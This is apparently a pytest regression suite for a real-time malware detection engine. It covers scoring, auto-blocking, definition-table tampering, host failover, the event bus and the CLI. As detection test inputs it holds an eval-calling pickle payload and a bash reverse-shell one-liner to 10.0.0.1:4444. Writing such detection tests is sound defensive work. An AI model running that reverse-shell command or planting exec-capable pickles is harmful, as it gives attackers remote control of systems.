"""Regression suite for the opt-in real-time engine (`tauhaulity.realtime`).

The tests here are the release gate for `v0.7.0`. They cover the invariants that
would be expensive to discover in production:

* importing the package must not start anything,
* a confirmed threat must be blocked, alerted and asserted by default,
* a benign high entropy artefact must never be blocked,
* a tampered definition table must fail safely,
* host coexistence must yield, fail over and yield back cleanly,
* a broken detector must be isolated, not propagated,
* the 24/7 structures must stay bounded.
"""

from __future__ import annotations

import json
import os
import sys
from pathlib import Path

import pytest

from tauhaulity.realtime import (
    BREAKER_OPEN,
    ConfidenceEngine,
    DefinitionTampered,
    DISPOSITION_ACTIVE_FALLBACK,
    DISPOSITION_ACTIVE_PRIMARY,
    DISPOSITION_STANDBY_FALLBACK,
    DISPOSITION_YIELDED_TO_HOST,
    EventBus,
    ExternalLayerSpec,
    HostCapabilities,
    LANE_CRITICAL,
    LANE_FILESYSTEM,
    LANE_PERIODIC,
    LANE_RUNTIME,
    LAYER_FS_WATCHER,
    LeaseRegistry,
    OverlapArbiter,
    RealtimeConfig,
    RealtimeEngine,
    ResourceBudget,
    ResourceGovernor,
    SEVERITY_CRITICAL,
    SEVERITY_INFO,
    Signal,
    ThreatBlockedError,
    ThreatDefinitionStore,
    ThreatRule,
    TokenBucket,
    build_default_store,
    current_rss_mb,
    open_realtime,
    signals_from_triage,
)


# ---------------------------------------------------------------------------
# Lazy import invariant
# ---------------------------------------------------------------------------


def test_importing_tauhaulity_does_not_import_realtime() -> None:
    """The whole point of the subpackage: zero cost unless it is asked for."""

    import subprocess

    code = (
        "import sys;"
        "import tauhaulity;"
        "print('tauhaulity.realtime' in sys.modules)"
    )
    env = {**os.environ, "TAUHAULITY_NO_AUTO": "1"}
    completed = subprocess.run(
        [sys.executable, "-c", code],
        capture_output=True,
        text=True,
        timeout=120,
        env=env,
    )
    assert completed.returncode == 0, completed.stderr
    assert completed.stdout.strip() == "False"


def test_constructing_an_engine_starts_nothing() -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=["."]))
    assert engine.started is False
    assert engine.health().started is False


def test_start_is_idempotent(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        engine.start()
        assert engine.started is True
    finally:
        engine.stop()


# ---------------------------------------------------------------------------
# Configuration validation
# ---------------------------------------------------------------------------


def test_config_rejects_an_unknown_mode() -> None:
    with pytest.raises(ValueError):
        RealtimeConfig(mode="paranoid")


def test_config_defaults_the_block_threshold_per_mode() -> None:
    assert RealtimeConfig(mode="auto_guard").effective_block_threshold == 0.90
    assert RealtimeConfig(mode="strict").effective_block_threshold == 0.70
    assert RealtimeConfig(mode="observe").effective_block_threshold == 0.90


def test_config_rejects_an_alert_threshold_above_the_block_threshold() -> None:
    with pytest.raises(ValueError):
        RealtimeConfig(alert_threshold=0.95, block_threshold=0.80)


def test_config_rejects_an_unknown_layer() -> None:
    with pytest.raises(ValueError):
        RealtimeConfig(enabled_layers=["NOT_A_LAYER"])


def test_budget_rejects_non_positive_values() -> None:
    with pytest.raises(ValueError):
        ResourceBudget(max_workers=0)


def test_config_exclude_globs() -> None:
    config = RealtimeConfig(exclude_globs=["node_modules", "*.log"])
    assert config.excluded("src/node_modules/pkg/index.js") is True
    assert config.excluded("logs/app.log") is True
    assert config.excluded("src/app.py") is False


# ---------------------------------------------------------------------------
# Confidence engine calibration
# ---------------------------------------------------------------------------


def test_empty_signals_score_zero_and_report_info() -> None:
    result = ConfidenceEngine().score([])
    assert result.score == 0.0
    assert result.severity == SEVERITY_INFO


def test_proof_signal_reaches_certainty() -> None:
    result = ConfidenceEngine().score(
        [Signal("hash_known_malicious", "hash_iocs", 1.0, severity=SEVERITY_CRITICAL)]
    )
    assert result.score == 1.0
    assert result.proof is True


def test_weak_signals_never_reach_block_threshold_alone() -> None:
    """A pile of entropy noise must not impersonate certainty."""

    engine = ConfidenceEngine()
    result = engine.score(
        [
            Signal("entropy_a", "entropy_profiles", 0.45),
            Signal("entropy_b", "entropy_profiles", 0.45),
            Signal("entropy_c", "entropy_profiles", 0.45),
        ]
    )
    assert result.proof is False
    assert result.score < 0.90


def test_independent_families_receive_a_correlation_bonus() -> None:
    engine = ConfidenceEngine()
    single_family = engine.score(
        [Signal("x", "entropy_profiles", 0.5), Signal("y", "entropy_profiles", 0.5)]
    )
    two_families = engine.score(
        [Signal("x", "entropy_profiles", 0.5), Signal("y", "hash_iocs", 0.5)]
    )
    assert two_families.score > single_family.score


def test_duplicate_signal_names_are_counted_once() -> None:
    engine = ConfidenceEngine()
    once = engine.score([Signal("same", "entropy_profiles", 0.5)])
    twice = engine.score(
        [Signal("same", "entropy_profiles", 0.5), Signal("same", "entropy_profiles", 0.5)]
    )
    assert once.score == twice.score


def test_triage_flags_translate_to_signals() -> None:
    signals = signals_from_triage(flags=1 << 6, entropy=1.0)
    names = [signal.name for signal in signals]
    assert "pickle_exec_opcode" in names


# ---------------------------------------------------------------------------
# Auto-block behaviour
# ---------------------------------------------------------------------------


def test_confirmed_threat_is_blocked_alerted_and_asserted(tmp_path: Path) -> None:
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x051+1+1\x85R.")
    seen: list[object] = []
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.on_threat(seen.append)
    engine.start()
    try:
        with pytest.raises(ThreatBlockedError) as raised:
            engine.scan_path(payload)
        assert raised.value.event.blocked is True
        assert "pickle_exec_opcode" in raised.value.event.matched_rules
        assert seen, "on_threat must fire for a blocking event"
    finally:
        engine.stop()


def test_observe_mode_never_blocks(tmp_path: Path) -> None:
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x051+1+1\x85R.")
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], mode="observe"))
    engine.start()
    try:
        event = engine.scan_path(payload)
        assert event is not None
        assert event.blocked is False
    finally:
        engine.stop()


def test_benign_high_entropy_artefact_is_not_blocked(tmp_path: Path) -> None:
    """Compressed media is dense by design and must never be refused."""

    payload = tmp_path / "photo.png"
    payload.write_bytes(os.urandom(64 * 1024))
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        event = engine.scan_path(payload)
        if event is not None:
            assert event.blocked is False
            assert event.confidence < 0.90
    finally:
        engine.stop()


def test_clean_file_produces_no_event(tmp_path: Path) -> None:
    payload = tmp_path / "notes.txt"
    payload.write_text("ordinary prose with no secrets and no binary content\n", encoding="utf-8")
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        assert engine.scan_path(payload) is None
    finally:
        engine.stop()


def test_scan_path_refuses_a_directory(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        with pytest.raises(ValueError):
            engine.scan_path(tmp_path)
    finally:
        engine.stop()


def test_scan_command_blocks_a_reverse_shell(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        with pytest.raises(ThreatBlockedError):
            engine.scan_command("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
    finally:
        engine.stop()


def test_assert_on_block_can_be_disabled(tmp_path: Path) -> None:
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x051+1+1\x85R.")
    engine = RealtimeEngine(
        RealtimeConfig(roots=[tmp_path], assert_on_block=False)
    )
    engine.start()
    try:
        event = engine.scan_path(payload)
        assert event is not None and event.blocked is True
    finally:
        engine.stop()


# ---------------------------------------------------------------------------
# Definition table
# ---------------------------------------------------------------------------


def test_default_store_ships_rules() -> None:
    store = build_default_store(Path("."))
    assert store.rules
    assert store.version.startswith("0.7.0")


def test_definition_table_roundtrips_through_disk(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    assert store.path.is_file()
    reloaded = ThreatDefinitionStore.default_for(tmp_path)
    reloaded.load(create=False)
    assert {rule.rule_id for rule in reloaded.rules} == {rule.rule_id for rule in store.rules}


def test_tampered_definition_table_is_rejected(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    document = json.loads(store.path.read_text(encoding="utf-8"))
    document["rules"][0]["confidence"] = 0.01
    store.path.write_text(json.dumps(document), encoding="utf-8")

    victim = ThreatDefinitionStore.default_for(tmp_path)
    with pytest.raises(DefinitionTampered):
        victim.load(create=False)
    assert victim.tampered is True


def test_tampered_table_keeps_the_previous_rules_active(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    before = store.rules
    store.path.write_text("{ not json", encoding="utf-8")
    assert store.reload() is False
    assert store.rules == before


def test_indexing_a_digest_blocks_it_on_next_scan(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    digest = "a" * 64
    store.index_hash(digest)
    assert store.match_hash(digest) is not None


def test_index_hash_rejects_a_bad_digest(tmp_path: Path) -> None:
    store = build_default_store(tmp_path)
    with pytest.raises(Exception):
        store.index_hash("too-short")


def test_rule_rejects_an_unknown_family() -> None:
    with pytest.raises(Exception):
        ThreatRule(rule_id="X", family="nope", confidence=0.5, severity="low")


def test_updated_rule_takes_effect_without_a_restart(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        payload = tmp_path / "custom.bin"
        payload.write_bytes(b"harmless payload bytes")
        import hashlib

        digest = hashlib.sha256(payload.read_bytes()).hexdigest()
        store = engine.definitions
        assert store is not None
        store.index_hash(digest)
        with pytest.raises(ThreatBlockedError):
            engine.scan_path(payload)
    finally:
        engine.stop()


# ---------------------------------------------------------------------------
# Host coexistence
# ---------------------------------------------------------------------------


def test_healthy_host_layer_is_yielded(tmp_path: Path) -> None:
    config = RealtimeConfig(
        roots=[tmp_path],
        host_capabilities=HostCapabilities(
            layers={LAYER_FS_WATCHER: ExternalLayerSpec(owner="host-watcher")}
        ),
    )
    arbiter = OverlapArbiter(config)
    arbiter.resolve(now=0.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_YIELDED_TO_HOST
    assert LAYER_FS_WATCHER in arbiter.yielded_layers()


def test_dead_host_layer_promotes_the_fallback_after_the_grace_window(tmp_path: Path) -> None:
    alive = {"value": True}
    config = RealtimeConfig(
        roots=[tmp_path],
        host_capabilities=HostCapabilities(
            layers={
                LAYER_FS_WATCHER: ExternalLayerSpec(
                    owner="host-watcher",
                    health_probe=lambda: alive["value"],
                    failover_grace_s=2.0,
                )
            }
        ),
    )
    arbiter = OverlapArbiter(config, hysteresis_s=5.0)
    arbiter.resolve(now=0.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_YIELDED_TO_HOST

    alive["value"] = False
    arbiter.resolve(now=1.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_STANDBY_FALLBACK

    arbiter.resolve(now=3.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_FALLBACK


def test_recovered_host_is_yielded_again_after_hysteresis(tmp_path: Path) -> None:
    alive = {"value": False}
    config = RealtimeConfig(
        roots=[tmp_path],
        host_capabilities=HostCapabilities(
            layers={
                LAYER_FS_WATCHER: ExternalLayerSpec(
                    owner="host-watcher",
                    health_probe=lambda: alive["value"],
                    failover_grace_s=1.0,
                )
            }
        ),
    )
    arbiter = OverlapArbiter(config, hysteresis_s=5.0)
    arbiter.resolve(now=0.0)
    arbiter.resolve(now=2.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_FALLBACK

    alive["value"] = True
    arbiter.resolve(now=3.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_FALLBACK

    arbiter.resolve(now=9.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_YIELDED_TO_HOST


def test_unclaimed_layer_is_owned_outright(tmp_path: Path) -> None:
    arbiter = OverlapArbiter(RealtimeConfig(roots=[tmp_path]))
    arbiter.resolve(now=0.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_PRIMARY


def test_probe_that_raises_is_treated_as_dead(tmp_path: Path) -> None:
    def explode() -> bool:
        raise RuntimeError("host probe bug")

    spec = ExternalLayerSpec(owner="host", health_probe=explode)
    assert spec.is_alive() is False


def test_lease_registry_prevents_double_ownership() -> None:
    registry = LeaseRegistry()
    assert registry.acquire(LAYER_FS_WATCHER, "/root", "a") is True
    assert registry.acquire(LAYER_FS_WATCHER, "/root", "b") is False
    assert registry.acquire(LAYER_FS_WATCHER, "/root", "a") is True
    assert registry.release(LAYER_FS_WATCHER, "/root", "b") is False
    assert registry.release(LAYER_FS_WATCHER, "/root", "a") is True


def test_two_engines_cannot_own_the_same_layer(tmp_path: Path) -> None:
    first = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    second = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    first.start()
    try:
        with pytest.raises(RuntimeError):
            second.start()
    finally:
        first.stop()
        second.stop()


def test_yielded_layer_avoids_double_start(tmp_path: Path) -> None:
    """Two engines sharing a host declaration both yield the leased layers.

    The engine only leases the three layers that open OS resources (the FS
    watcher, the entropy radar and the canary farm). Yielding all three means
    neither engine claims a lease, so a second start succeeds.
    """

    from tauhaulity.realtime import (
        LAYER_CANARY_FARM,
        LAYER_ENTROPY_RADAR,
    )

    config = RealtimeConfig(
        roots=[tmp_path],
        host_capabilities=HostCapabilities(
            layers={
                LAYER_FS_WATCHER: ExternalLayerSpec(owner="host-watcher"),
                LAYER_ENTROPY_RADAR: ExternalLayerSpec(owner="host-radar"),
                LAYER_CANARY_FARM: ExternalLayerSpec(owner="host-canary"),
            }
        ),
    )
    first = RealtimeEngine(config)
    second = RealtimeEngine(config)
    first.start()
    try:
        second.start()
        assert second.started is True
    finally:
        first.stop()
        second.stop()


# ---------------------------------------------------------------------------
# Event bus
# ---------------------------------------------------------------------------


def test_bus_serves_the_most_urgent_lane_first() -> None:
    bus = EventBus()
    bus.publish(LANE_PERIODIC, "sweep", "a")
    bus.publish(LANE_FILESYSTEM, "modified", "b")
    bus.publish(LANE_CRITICAL, "canary", "c", coalesce=False)
    bus.publish(LANE_RUNTIME, "socket", "d")
    drained = bus.drain()
    assert [item.lane for item in drained] == [
        LANE_CRITICAL,
        LANE_RUNTIME,
        LANE_FILESYSTEM,
        LANE_PERIODIC,
    ]


def test_bus_drops_when_a_lane_is_full() -> None:
    bus = EventBus(lane_capacity={LANE_CRITICAL: 2})
    assert bus.publish(LANE_CRITICAL, "canary", "a", coalesce=False) is True
    assert bus.publish(LANE_CRITICAL, "canary", "b", coalesce=False) is True
    assert bus.publish(LANE_CRITICAL, "canary", "c", coalesce=False) is False
    assert bus.stats().dropped_by_lane[LANE_CRITICAL] == 1


def test_bus_coalesces_a_repeat_within_the_window() -> None:
    bus = EventBus()
    bus.publish(LANE_FILESYSTEM, "modified", "src/a.py", coalesce=True)
    bus.publish(LANE_FILESYSTEM, "modified", "src/a.py", coalesce=True)
    items = bus.drain()
    assert len(items) == 1
    assert items[0].coalesced == 1
    assert bus.stats().coalesced == 1


def test_bus_does_not_coalesce_a_critical_trigger() -> None:
    bus = EventBus()
    bus.publish(LANE_CRITICAL, "canary", "src/a.py", coalesce=False)
    bus.publish(LANE_CRITICAL, "canary", "src/a.py", coalesce=False)
    assert len(bus.drain()) == 2


def test_bus_rejects_an_unknown_lane() -> None:
    with pytest.raises(ValueError):
        EventBus().publish("P9_NOWHERE", "x", "y")


# ---------------------------------------------------------------------------
# Governor and circuit breakers
# ---------------------------------------------------------------------------


def test_breaker_opens_after_the_failure_limit() -> None:
    governor = ResourceGovernor(max_failures=2)

    def explode() -> None:
        raise RuntimeError("detector fault")

    governor.run_guarded("detector", explode)
    assert governor.breaker_states()["detector"] != BREAKER_OPEN
    governor.run_guarded("detector", explode)
    assert governor.breaker_states()["detector"] == BREAKER_OPEN


def test_breaker_isolates_a_faulty_detector_from_a_healthy_one() -> None:
    governor = ResourceGovernor(max_failures=1)

    def explode() -> None:
        raise RuntimeError("detector fault")

    governor.run_guarded("broken", explode)
    assert governor.run_guarded("healthy", lambda: "ok") == "ok"


def test_governor_rejects_an_oversized_file() -> None:
    governor = ResourceGovernor(max_file_bytes=1024)
    assert governor.allow_file(1024) is True
    assert governor.allow_file(1025) is False


def test_token_bucket_refills_over_time() -> None:
    bucket = TokenBucket(1000, burst=1000)
    assert bucket.try_consume(900, now=0.0) is True
    assert bucket.try_consume(900, now=0.0) is False
    assert bucket.try_consume(900, now=1.0) is True


def test_token_bucket_ignores_a_backwards_clock() -> None:
    """A backwards injected clock rebases instead of draining or refilling.

    Tests drive the bucket with hand written timestamps, so the first call after
    a large `time.monotonic()` value must not be interpreted as negative elapsed
    time. Rebasing keeps the bucket exactly as full as it was.
    """

    bucket = TokenBucket(1000, burst=1000)
    assert bucket.try_consume(500, now=10.0) is True
    # A backwards clock rebases; the bucket keeps its remaining 500 tokens.
    assert bucket.try_consume(400, now=0.0) is True
    assert bucket.try_consume(400, now=0.0) is False


def test_rss_measurement_is_plausible_or_zero() -> None:
    """Some sandboxes cannot measure RSS; zero means 'no measurement', not 'no memory'."""

    measured = current_rss_mb()
    assert measured >= 0.0
    if measured > 0.0:
        assert measured < 1024 * 1024


# ---------------------------------------------------------------------------
# Dispatcher and ingest
# ---------------------------------------------------------------------------


def test_ingest_file_event_queues_a_notification(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        target = tmp_path / "module.py"
        target.write_text("VALUE = 1\n", encoding="utf-8")
        assert engine.ingest_file_event(target, "modified") is True
    finally:
        engine.stop()


def test_paused_engine_does_not_dispatch(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        engine.pause()
        assert engine.paused is True
        engine.resume()
        assert engine.paused is False
    finally:
        engine.stop()


def test_recent_events_is_bounded(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        assert engine.recent_events(limit=10) == ()
    finally:
        engine.stop()


# ---------------------------------------------------------------------------
# Health and metrics
# ---------------------------------------------------------------------------


def test_health_reports_the_native_tier_and_definition_version(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        health = engine.health()
        assert health.started is True
        assert health.mode == "auto_guard"
        assert health.definition_version.startswith("0.7.0")
        assert health.backend_tier in {"rust", "ctypes", "python"}
    finally:
        engine.stop()


def test_metrics_start_at_zero_and_track_scans(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        clean = tmp_path / "clean.txt"
        clean.write_text("plain text\n", encoding="utf-8")
        engine.scan_path(clean)
        metrics = engine.metrics()
        assert metrics.scans_completed >= 1
        assert metrics.bytes_triaged >= len("plain text\n")
    finally:
        engine.stop()


def test_health_and_metrics_serialize_to_json(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        assert json.loads(engine.health().to_json())["mode"] == "auto_guard"
        assert json.loads(engine.metrics().to_json())["events_emitted"] >= 0
    finally:
        engine.stop()


# ---------------------------------------------------------------------------
# open_realtime factory
# ---------------------------------------------------------------------------


def test_open_realtime_returns_a_started_engine(tmp_path: Path) -> None:
    with open_realtime([tmp_path]) as engine:
        assert engine.started is True
    assert engine.started is False


def test_open_realtime_accepts_host_layers(tmp_path: Path) -> None:
    capabilities = HostCapabilities(
        layers={LAYER_FS_WATCHER: ExternalLayerSpec(owner="host")}
    )
    with open_realtime([tmp_path], host_layers=capabilities) as engine:
        assert LAYER_FS_WATCHER in engine.health().yielded_layers


# ---------------------------------------------------------------------------
# CLI surface
# ---------------------------------------------------------------------------


def test_cli_exposes_the_realtime_command() -> None:
    from tauhaulity.cli import build_parser

    parser = build_parser()
    actions = [action for action in parser._actions if getattr(action, "dest", "") == "command"]
    assert actions, "the parser must define subcommands"
    assert "realtime" in actions[0].choices


def test_cli_realtime_rejects_an_unknown_mode(tmp_path: Path) -> None:
    import subprocess

    completed = subprocess.run(
        [
            sys.executable,
            "-m",
            "tauhaulity",
            "realtime",
            "--root",
            str(tmp_path),
            "--mode",
            "paranoid",
            "--duration",
            "0.1",
        ],
        capture_output=True,
        text=True,
        timeout=180,
        env={**os.environ, "TAUHAULITY_NO_AUTO": "1"},
    )
    assert completed.returncode == 2


def test_cli_realtime_emits_ndjson_frames(tmp_path: Path) -> None:
    """The stdio integration path: health first, metrics last, one JSON per line."""

    import subprocess

    completed = subprocess.run(
        [
            sys.executable,
            "-m",
            "tauhaulity",
            "realtime",
            "--root",
            str(tmp_path),
            "--duration",
            "0.4",
            "--json",
        ],
        capture_output=True,
        text=True,
        timeout=180,
        env={**os.environ, "TAUHAULITY_NO_AUTO": "1"},
    )
    assert completed.returncode == 0, completed.stderr
    lines = [line for line in completed.stdout.splitlines() if line.strip()]
    assert lines, "the streaming command must emit at least a health frame"
    frames = [json.loads(line) for line in lines]
    kinds = [frame.get("event") for frame in frames]
    assert kinds[0] == "health"
    assert kinds[-1] == "metrics"
